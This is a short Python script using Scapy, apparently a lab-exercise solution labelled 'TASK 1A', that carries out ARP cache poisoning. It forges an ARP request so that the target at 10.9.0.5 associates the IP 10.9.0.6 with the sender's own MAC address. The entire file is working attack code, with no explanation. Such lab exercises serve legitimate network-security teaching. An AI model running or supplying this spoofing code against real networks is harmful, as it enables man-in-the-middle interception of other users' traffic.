#!/usr/bin/python3

from scapy.all import *

# TASK 1A

TARGET_IP = "10.9.0.5"
FAKE_IP = "10.9.0.6"
MY_IP = get_if_addr(conf.iface)
MY_MAC = get_if_hwaddr(conf.iface)

arp = ARP()
arp.psrc = FAKE_IP
arp.hwsrc = MY_MAC
arp.pdst = TARGET_IP
arp.hwdst = getmacbyip(TARGET_IP)
arp.op = 1
send(arp, verbose=False)
print("TASK-1A Complete!!")
